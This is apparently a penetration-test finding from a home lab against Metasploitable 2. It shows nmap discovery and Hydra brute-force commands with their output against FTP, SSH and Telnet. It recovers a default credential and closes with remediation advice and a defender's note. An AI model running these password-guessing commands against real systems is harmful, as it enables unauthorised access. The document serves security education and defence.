# Pentest Finding — Weak / Default Credentials (SSH, Telnet, FTP)

**Engagement:** Home lab / Metasploitable 2
**Date:** 25 December 2026
**Tester:** Harshit Gupta
**Target:** `192.168.56.101` (Metasploitable 2) — isolated host-only lab network

---

## Summary

The host exposes multiple remote-login services (SSH, Telnet, FTP) that accept a **weak, default credential** (`msfadmin` / `msfadmin`). A password-guessing (brute-force) attack with Hydra recovered the credential, granting authenticated access to the system. No software exploit was required — the weakness is the password itself. Weak and reused credentials are among the most common causes of real-world breaches.

| | |
|---|---|
| **Severity** | 🟠 High (authenticated access via guessable credentials) |
| **Vulnerability class** | Weak / default credentials (CWE-521, CWE-1392) |
| **Affected services** | FTP `21/tcp`, SSH `22/tcp`, Telnet `23/tcp` |
| **Credential found** | `msfadmin` / `msfadmin` |
| **Tooling** | Hydra 9.7 |

---

## 1. Discovery

Several plaintext/remote-login services were found open:

```
sudo nmap -p 21,22,23 192.168.56.101

21/tcp open  ftp
22/tcp open  ssh
23/tcp open  telnet
```

Telnet (port 23) is itself a weakness — it transmits credentials in **cleartext** and should not be in use at all.

## 2. Attack — and adapting when tools fail

A short password list including common defaults was used:

```
nano passwords.txt   # 123456, password, admin, root, msfadmin, letmein
```

Brute-force was attempted against each service. This is a realistic account of what worked and what did not:

**SSH — failed (crypto mismatch):**
```
hydra -l msfadmin -P passwords.txt ssh://192.168.56.101
[ERROR] kex error : no match for method mac algo client->server
```
Modern Kali's SSH client refuses the target's obsolete, weak MAC algorithms, so no connection could be negotiated. (A real admin connecting to such a legacy host would re-enable them explicitly: `ssh -oMACs=+hmac-sha1 -oKexAlgorithms=+diffie-hellman-group1-sha1 ...`.)

**Telnet — failed (unreliable module):**
```
hydra -l msfadmin -P passwords.txt -t 1 telnet://192.168.56.101
[WARNING] telnet is by its nature unreliable to analyze
1 of 1 target completed, 0 valid password found
```
Hydra's Telnet module could not reliably parse the login prompts, so it failed to confirm the credential even though it is valid.

**FTP — success:**
```
hydra -l msfadmin -P passwords.txt ftp://192.168.56.101

[21][ftp] host: 192.168.56.101   login: msfadmin   password: msfadmin
1 of 1 target successfully completed, 1 valid password found
```
FTP's simple, well-defined responses (`230 Login successful` / `530 Login incorrect`) let Hydra confirm the credential cleanly.

> *Evidence: `01-nmap-services.png`, `02-ssh-telnet-fail.png`, `03-ftp-success.png`*

**Takeaway:** the vulnerability (a weak, shared default password) is identical across all three services; only the *tooling reliability* differed. When a tool fails, a tester changes approach and verifies by another route rather than concluding the target is safe.

## 3. Impact

The recovered credential belongs to `msfadmin`, an account with `sudo` rights on this host, so it leads to full administrative control. More broadly, guessable or default credentials let an attacker log in through the front door with no exploit, bypassing most technical defences. If the same password is reused elsewhere, one guess compromises many systems.

## Remediation

1. **Enforce strong, unique passwords** and change all defaults; block common passwords.
2. **Enable multi-factor authentication** on remote-access services.
3. **Disable Telnet entirely**; use SSH only, with modern key exchange and ciphers. Prefer key-based SSH auth over passwords.
4. **Rate-limit and lock out** repeated failed logins (e.g. fail2ban), and restrict remote-login services to trusted networks/VPN.
5. **Monitor for brute-force patterns** — many failed logins from one source in a short window (the exact signal a SOC log analyser should alert on).

## Defender's note

The attack produces a burst of failed authentications from a single source IP — the same pattern detected by the SSH brute-force log analyser I built earlier in this project (`python/log-analyzer`). This finding is the offensive counterpart to that defensive tool.

## References

- CWE-521: Weak Password Requirements
- CWE-1392: Use of Default Credentials
